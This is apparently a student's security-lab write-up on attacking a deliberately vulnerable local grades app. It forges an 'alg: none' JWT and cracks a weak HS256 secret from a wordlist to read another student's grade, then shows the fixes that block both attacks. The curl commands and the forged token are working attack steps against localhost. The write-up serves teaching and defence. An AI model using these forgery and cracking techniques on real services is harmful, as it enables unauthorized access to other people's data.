# Class 6 - Break a login (forge a token)

## Student

- Yuchen Ye (叶与陈) - 2023901708

## What this class asks

Not to fix anything - to **be the attacker**. Read another student's grade by handing the server a
token it never issued, two different ways. The grade I read belongs to bob; the finding is worth more
than the commands.

## The finding

```
FORGED-TOKEN FINDING - NotesApp flaw #4 (auth)
What I read: bob's grade (12.6) and comment ("Solid work, keep it up."), via /api/notes/3
Break 1: a JWT with "alg":"none" and no signature; role set to "teacher"
Break 2: cracked the HS256 secret (s3cr3t) from a wordlist; signed a real teacher token
Why it worked: the server let the TOKEN choose how to verify, AND its secret was guessable
```

## Break 1 - the token that says "trust me"

`/api/notes/<id>` trusts a `Bearer` token and never asks who signed it. So I built one out of thin
air: a header claiming `alg: none`, a payload claiming to be a teacher, and an empty signature.

```
$ python3 -c '...' ; FORGED=$(forge none)   # header {"alg":"none","typ":"JWT"}
$ echo "$FORGED"
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VyX2lkIjoxLCJ1c2VybmFtZSI6ImV2ZSIsInJvbGUiOiJ0ZWFjaGVyIn0.

$ curl -s -H "Authorization: Bearer $FORGED" localhost:8080/api/notes/3
{"class_id":1,"class_name":"Mathematics","comment":"Solid work, keep it up.","grade":12.6,
 "id":3,"student":"bob","student_id":7}
```

No key, no password, no account. The empty signature after the last dot is the whole attack: the
server read `alg: none`, concluded "nothing to verify", and believed the payload.

Note the payload needed no `student_id`: `role: teacher` alone unlocks every note, because that is
what teachers legitimately do.

## Break 2 - the token that is properly signed, with a key I guessed

Break 1 is a bug, but it is also the kind of bug that gets patched. So the second path assumes a
server that only accepts HS256 - and asks: could I just sign the token myself?

The secret was `s3cr3t`: eight characters, a l33t spelling of "secret". A small list of common
passwords plus their leet variants (1233 candidates, generated, not a curated hit list) recovers it
in about a millisecond:

```
$ python3 crack.py        # HMAC-SHA256 over the signing input, candidate by candidate
candidates tried: 1233
secret found: 's3cr3t'  in 1 ms
```

With the key, the forgery is not a forgery any more - it is a valid token:

```
$ curl -s -H "Authorization: Bearer $SIGNED" localhost:8080/api/notes/3
{"class_id":1,"class_name":"Mathematics","comment":"Solid work, keep it up.","grade":12.6, ...}
```

Same grade, and this token has a perfectly good signature. **The signature was never the problem;
the key was.**

Controls, so the result is not "anything works":

```
no token                     -> 401 {"error":"unauthorized"}
HS256 signed with a wrong key -> 401 {"error":"unauthorized"}
```

## Why it worked

Two mistakes that multiply:

1. **The token chose the algorithm.** `verify_jwt()` read `header["alg"]` and then obeyed it. `none`
   meant "skip the check". The attacker was allowed to pick the lock's setting.
2. **The key was a word.** `s3cr3t` is eight characters and appears in every "top 100 passwords"
   list with leet substitutions. A secret that a laptop guesses in a millisecond is not a secret.

Either one alone is a hole; together, break 1 needs no key and break 2 needs no bug.

## Not fixed today

Class 7 closes this three ways, and the current code has all three: `alg` must be exactly `HS256`
(the header only gets to *state* what the server already decided), a token with no signature is never
valid, and the secret is 64 random hex characters.

Proof that today's forged tokens are now dead - same request, current `main`:

```
real HS256 token, current secret -> 200  (bob's own note, legitimately)
the alg=none clone from above    -> 401 {"error":"unauthorized"}
HS256 signed with 's3cr3t'       -> 401 {"error":"unauthorized"}
```

## How this was run

The machine used for this lab has no Docker and no PostgreSQL, so the app ran against a small
SQLite compatibility layer with the same `%s` placeholder API; templates, Argon2 and the Flask
routing are the real ones. To attack the vulnerable code rather than the fixed code I checked out the
tree as it was **before** the Class 7 commit (`b48d9b9^`) - that state is what this class assumes,
and the fixed-state results above come from the current `main`.

## The lesson

A token is a claim, not a proof - and it is only worth what the verifier does with it. If the attacker
can choose the algorithm, the strongest signature in the world is optional. If the key is a word, the
signature is decoration. Verify with a policy you decided yourself, and don't let anything you hand to
the client become the thing that decides how you check it.
